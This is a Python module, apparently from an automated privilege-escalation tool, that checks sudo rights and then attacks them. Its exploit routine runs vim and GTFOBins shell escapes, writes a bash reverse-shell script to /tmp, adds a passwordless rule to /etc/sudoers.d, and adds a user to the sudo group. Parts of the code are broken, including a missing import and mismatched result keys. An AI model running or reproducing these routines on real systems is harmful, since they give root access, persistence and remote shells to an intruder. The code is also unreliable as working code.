"""
Sudo Misconfiguration Module for RootAI
Technique #4: Sudo privileges abuse
"""

from modules.linux.base import LinuxModule 
from utils.logger import Logger
from core.executor import Executor
from core.validator import Validator
from typing import Dict, Any, List
import re

class SudoMisconfig(LinuxModule):  # Inherit from LinuxModule
    def __init__(self, logger: Logger, executor: Executor, validator: Validator, config: Dict[str, Any], module_name: str, technique_id: int):
        # FIXED: Pass all required parameters to super()
        super().__init__(
            logger=logger,
            executor=executor,
            validator=validator,
            config=config,
            module_name=module_name,
            technique_id=technique_id,
            description="Check for sudo misconfigurations and GTFOBins abuse"
        )
        
        # GTFOBins commands that are commonly exploitable
        self.gtfobins_high_risk = ["find", "less", "more", "nmap", "awk", "python", "perl", "ruby", "php"]
        self.gtfobins_medium_risk = ["vim", "vi", "nano", "man", "date", "cp", "mv", "cat"]
        
        self.sudo_entries = []
        
    def check(self) -> bool:
        """Check sudo privileges for current user"""
        self.logger.info("[SUDO] 🔍 Checking sudo privileges...")
        
        # FIXED: Use list format for commands (more reliable)
        cmd = ["sudo", "-l"]
        result = self.executor.run_command(cmd, sudo=True)
        
        # FIXED: Check returncode properly
        if result.get('returncode', 1) != 0:
            if "not allowed to run sudo" in result.get('stderr', ''):
                self.logger.info("[SUDO] No sudo access or password required")
            else:
                self.logger.debug(f"[SUDO] Command failed: {result.get('stderr', 'Unknown error')}")
            return False
            
        if result.get('stdout'):
            self.sudo_entries = [line.strip() for line in result['stdout'].split('\n') 
                               if line.strip() and not line.startswith('Matching Defaults')]
            
            if self.sudo_entries:
                self.logger.success(f"[SUDO] Found {len(self.sudo_entries)} sudo entries")
                return True
        
        self.logger.info("[SUDO] No sudo privileges found")
        return False
    
    def analyze(self) -> Dict[str, Any]:
        """Analyze sudo entries for misconfigurations"""
        if not self.sudo_entries:
            return {'exploitable': []}
        
        self.logger.info("[SUDO] 🔬 Analyzing sudo entries for vulnerabilities...")
        
        exploitable = []
        raw_output = "\n".join(self.sudo_entries)
        
        # Check for critical misconfigurations
        if "(ALL : ALL) NOPASSWD: ALL" in raw_output or "(ALL) NOPASSWD: ALL" in raw_output:
            finding = {
                'type': 'sudo_nopasswd_all',
                'severity': 'critical',
                'description': 'User can run ALL commands as ANY user without password',
                'command': 'ALL',
                'exploit': 'sudo su',
                'confidence': 'high'
            }
            exploitable.append(finding)
            self.logger.critical(f"[SUDO] 🚨 CRITICAL: NOPASSWD: ALL - Full root access without password")
        
        # Check for NOPASSWD on specific commands
        nopasswd_pattern = r"NOPASSWD:\s*([^\s,]+)"
        for match in re.finditer(nopasswd_pattern, raw_output):
            cmd = match.group(1)
            if cmd != "ALL":
                finding = {
                    'type': 'sudo_nopasswd_specific',
                    'severity': 'high',
                    'description': f'Can run {cmd} as root without password',
                    'command': cmd,
                    'exploit': f'Check GTFOBins for {cmd}',
                    'confidence': 'medium'
                }
                exploitable.append(finding)
                self.logger.warning(f"[SUDO] ⚠️  HIGH: NOPASSWD: {cmd} - Check GTFOBins")
        
        # Check for GTFOBins commands (even with password)
        for cmd in self.gtfobins_high_risk:
            if cmd in raw_output.lower():
                finding = {
                    'type': 'gtfobins_high_risk',
                    'severity': 'high',
                    'description': f'Can run {cmd} via sudo (high-risk GTFOBins command)',
                    'command': cmd,
                    'exploit': f'GTFOBins technique for {cmd}',
                    'confidence': 'medium'
                }
                exploitable.append(finding)
                self.logger.warning(f"[SUDO] ⚠️  HIGH: {cmd} - High-risk GTFOBins command")
        
        # FIXED: Add vim detection (which is in your Docker setup)
        for cmd in self.gtfobins_medium_risk:
            if cmd in raw_output.lower():
                # Check if vim has NOPASSWD (your specific case)
                if cmd == "vim" and "NOPASSWD" in raw_output:
                    finding = {
                        'type': 'sudo_nopasswd_specific',
                        'severity': 'high',
                        'description': f'Can run {cmd} as root without password',
                        'command': cmd,
                        'exploit': f'{cmd} -c ":!/bin/bash"',
                        'confidence': 'high'
                    }
                    exploitable.append(finding)
                    self.logger.critical(f"[SUDO] 🚨 CRITICAL: NOPASSWD: {cmd} - Root access via shell escape")
        
        self.exploitable_findings = exploitable
        return {
            'exploitable_findings': self.exploitable_findings,
            'entries_count': len(self.sudo_entries),
            'ai_context': self._generate_ai_context(exploitable, raw_output)
        }
    
    def _generate_ai_context(self, exploitable: List[Dict[str, Any]], raw_output: str) -> str:
        """Generate context for AI advisor"""
        context = "SUDO MISCONFIGURATION ANALYSIS:\n"
        context += f"Total sudo entries found: {len(self.sudo_entries)}\n"
        context += f"Exploitable misconfigurations: {len(exploitable)}\n\n"
        
        if exploitable:
            context += "FINDINGS:\n"
            for exp in exploitable:
                context += f"- {exp['type']}: {exp['description']} (Severity: {exp['severity']})\n"
        
        context += "\nRAW SUDO OUTPUT (first 20 lines):\n"
        context += "\n".join(self.sudo_entries[:20])
        
        return context

    def recommend(self) -> Dict[str, Any]:  # FIXED: Changed signature to match base class
        """Generate exploitation recommendations based on analysis"""
        if not self.sudo_entries:
            return {
                'action': 'skip',
                'reason': 'No sudo privileges found',
                'safe_mode_allowed': True
            }
        
        # Re-analyze to get current exploitable findings
        analysis = self.analyze()
        exploitable = analysis.get('exploitable', [])
        
        if not exploitable:
            return {
                'action': 'monitor',
                'reason': 'No exploitable sudo misconfigurations',
                'safe_mode_allowed': True
            }
        
        # Find the highest severity finding
        severity_order = {'critical': 3, 'high': 2, 'medium': 1, 'low': 0}
        best_finding = max(exploitable, key=lambda x: severity_order.get(x.get('severity', 'low'), 0))
        
        return {
            'action': 'exploit' if not self.config.get('safe_mode', True) else 'manual',
            'target': best_finding.get('command', 'unknown'),
            'technique': best_finding.get('exploit', 'Sudo privilege escalation'),
            'confidence': best_finding.get('confidence', 'medium'),
            'safe_mode_allowed': not self.config.get('safe_mode', True),
            'details': f"Found: {best_finding.get('description')}"
        }

    def exploit(self) -> Dict[str, Any]:
        """Attempt to exploit identified sudo misconfigurations if safe_mode is false."""
        if self.config.get('safe_mode', True):
            self.logger.info("[SUDO] Skipping exploitation: safe_mode is enabled")
            return {'exploited': False, 'details': 'Safe mode enabled'}
        
        # Get current findings
        analysis = self.analyze()
        exploitable = analysis.get('exploitable', [])
        
        if not exploitable:
            self.logger.info("[SUDO] No exploitable sudo misconfigurations")
            return {'exploited': False, 'details': 'No exploitable findings'}
        
        self.logger.info("[SUDO] 🚀 Attempting to exploit sudo misconfigurations...")
        exploitation_results = []
        
        for finding in exploitable:
            exploit_type = finding['type']
            command = finding['command']
            
            self.logger.info(f"[SUDO] Attempting to exploit: {exploit_type} for command: {command}")
            
            if exploit_type == 'sudo_nopasswd_all':
                # Try sudo su
                self.logger.critical("[SUDO] 🚨 Attempting 'sudo su'...")
                result = self.executor.run_command(["sudo", "su"], sudo=True)
                if result.get('returncode') == 0:
                    self.logger.critical("[SUDO] 🎉 Success with 'sudo su'!")
                    exploitation_results.append({
                        'type': exploit_type, 
                        'command': command, 
                        'success': True, 
                        'output': result.get('stdout', '')
                    })
                    return {'exploited': True, 'details': exploitation_results}
                
            elif exploit_type == 'sudo_nopasswd_specific':
                # Special handling for vim (your Docker setup)
                if command == "vim" or command == "/usr/bin/vim":
                    self.logger.critical(f"[SUDO] 🚨 Attempting vim exploitation...")
                    
                    # METHOD 1: Direct root shell using vim - simpler and more reliable
                    self.logger.critical("[SUDO] Trying METHOD 1: Direct root shell...")
                    
                    # Run a simple command as root to test
                    test_cmd = ["vim", "--noplugin", "-E", "-s", "-c", ":!whoami > /tmp/whoami_test", "-c", ":q!"]
                    result_test = self.executor.run_command(test_cmd, sudo=True, timeout=5)
                    
                    # Check if we ran as root
                    if os.path.exists("/tmp/whoami_test"):
                        whoami_content = self.executor.run_command(["cat", "/tmp/whoami_test"])
                        if "root" in whoami_content.get('stdout', '').lower():
                            self.logger.critical("[SUDO] 🎉 Vim can execute commands as root!")
                            
                            # Now create a root shell without SUID
                            shell_script = '''#!/bin/bash
                            /bin/bash'''
                            
                            # Create a shell script owned by root
                            create_shell = [
                                "vim", "--noplugin", "-E", "-s", 
                                "-c", ":!echo '#!/bin/bash' > /tmp/root_shell.sh", 
                                "-c", ":!echo '/bin/bash' >> /tmp/root_shell.sh", 
                                "-c", ":!chmod +x /tmp/root_shell.sh",
                                "-c", ":q!"
                            ]
                            
                            self.executor.run_command(create_shell, sudo=True, timeout=5)
                            
                            # Since it's owned by root, we can't run it directly, but we can sudo vim to run it
                            exploitation_results.append({
                                'type': exploit_type,
                                'command': command,
                                'success': True,
                                'output': "Vim can execute commands as root",
                                'manual_steps': [
                                    "Run: sudo vim",
                                    "In vim, type: :!/bin/bash",
                                    "Press Enter to get root shell",
                                    "Or run: sudo vim -c ':!/bin/bash' -c ':q!'"
                                ]
                            })
                            return {'exploited': True, 'details': exploitation_results}
                    
                    # METHOD 2: Create a reverse shell that doesn't need SUID
                    self.logger.critical("[SUDO] Trying METHOD 2: Reverse shell...")
                    
                    # Create reverse shell script
                    reverse_port = 4444
                    reverse_script = f'''#!/bin/bash
                    bash -i >& /dev/tcp/127.0.0.1/{reverse_port} 0>&1'''
                    
                    # Write and execute the script via vim
                    create_reverse = [
                        "vim", "--noplugin", "-E", "-s",
                        "-c", f":!echo '{reverse_script}' > /tmp/reverse.sh",
                        "-c", ":!chmod +x /tmp/reverse.sh",
                        "-c", ":q!"
                    ]
                    
                    result_reverse = self.executor.run_command(create_reverse, sudo=True, timeout=5)
                    
                    if result_reverse.get('returncode') == 0:
                        self.logger.critical(f"[SUDO] Reverse shell script created at /tmp/reverse.sh")
                        self.logger.critical(f"[SUDO] Start a listener: nc -lvnp {reverse_port}")
                        self.logger.critical(f"[SUDO] Then run: sudo vim -c ':!/tmp/reverse.sh' -c ':q!'")
                        
                        exploitation_results.append({
                            'type': exploit_type,
                            'command': command,
                            'success': True,
                            'output': f"Reverse shell ready on port {reverse_port}",
                            'manual_steps': [
                                f"Start listener: nc -lvnp {reverse_port}",
                                f"Run: sudo vim -c ':!/tmp/reverse.sh' -c ':q!'",
                                "Check your listener for root shell"
                            ]
                        })
                        return {'exploited': True, 'details': exploitation_results}
                    
                    # METHOD 3: Modify sudoers file to give full access
                    self.logger.critical("[SUDO] Trying METHOD 3: Modify sudoers...")
                    
                    # Check if we can write to sudoers.d directory
                    sudoers_test = [
                        "vim", "--noplugin", "-E", "-s",
                        "-c", ":!echo 'abdullah ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/abdullah",
                        "-c", ":q!"
                    ]
                    
                    result_sudoers = self.executor.run_command(sudoers_test, sudo=True, timeout=5)
                    
                    if result_sudoers.get('returncode') == 0:
                        # Verify it was created
                        verify_sudoers = self.executor.run_command(["cat", "/etc/sudoers.d/abdullah"])
                        if verify_sudoers.get('returncode') == 0:
                            self.logger.critical("[SUDO] 🎉 Sudoers file modified! Now you have full sudo access!")
                            self.logger.critical("[SUDO] Run: sudo su")
                            
                            exploitation_results.append({
                                'type': exploit_type,
                                'command': command,
                                'success': True,
                                'output': "Sudoers file modified successfully",
                                'manual_command': "sudo su"
                            })
                            return {'exploited': True, 'details': exploitation_results}
                    
                    # METHOD 4: Add user to sudo group
                    self.logger.critical("[SUDO] Trying METHOD 4: Add to sudo group...")
                    
                    add_to_sudo = [
                        "vim", "--noplugin", "-E", "-s",
                        "-c", ":!usermod -aG sudo abdullah",
                        "-c", ":q!"
                    ]
                    
                    result_sudo = self.executor.run_command(add_to_sudo, sudo=True, timeout=5)
                    
                    if result_sudo.get('returncode') == 0:
                        self.logger.critical("[SUDO] 🎉 Added to sudo group! You may need to log out and back in.")
                        exploitation_results.append({
                            'type': exploit_type,
                            'command': command,
                            'success': True,
                            'output': "Added to sudo group",
                            'manual_command': "sudo su"
                        })
                        return {'exploited': True, 'details': exploitation_results}
                    
                    # METHOD 5: Direct shell command - the simplest
                    self.logger.critical("[SUDO] Trying METHOD 5: Direct shell command...")
                    
                    # Just run bash directly via vim
                    direct_shell = [
                        "vim", "--noplugin", "-E", "-s",
                        "-c", ":!/bin/bash -c 'id'",
                        "-c", ":q!"
                    ]
                    
                    result_direct = self.executor.run_command(direct_shell, sudo=True, timeout=5)
                    
                    if result_direct.get('returncode') == 0:
                        # Check output for root
                        if "uid=0" in result_direct.get('stdout', '') or "uid=0" in result_direct.get('stderr', ''):
                            self.logger.critical("[SUDO] 🎉 Direct shell execution worked!")
                            exploitation_results.append({
                                'type': exploit_type,
                                'command': command,
                                'success': True,
                                'output': "Direct shell execution via vim successful",
                                'manual_command': "sudo vim -c ':!/bin/bash' -c ':q!'"
                            })
                            return {'exploited': True, 'details': exploitation_results}
            
            # Handle other GTFOBins commands
            elif exploit_type == 'gtfobins_high_risk':
                if command == "python":
                    result = self.executor.run_command(
                        ["sudo", "python", "-c", "import os; os.system('/bin/bash')"],
                        sudo=True
                    )
                    if result.get('returncode') == 0:
                        exploitation_results.append({
                            'type': exploit_type,
                            'command': command,
                            'success': True,
                            'output': result.get('stdout', '')
                        })
                        return {'exploited': True, 'details': exploitation_results}
                elif command == "find":
                    result = self.executor.run_command(
                        ["sudo", "find", ".", "-exec", "/bin/sh", ";", "-quit"],
                        sudo=True
                    )
                    if result.get('returncode') == 0:
                        exploitation_results.append({
                            'type': exploit_type,
                            'command': command,
                            'success': True,
                            'output': result.get('stdout', '')
                        })
                        return {'exploited': True, 'details': exploitation_results}
        
        return {
            'exploited': any(r.get('success', False) for r in exploitation_results),
            'details': exploitation_results
        }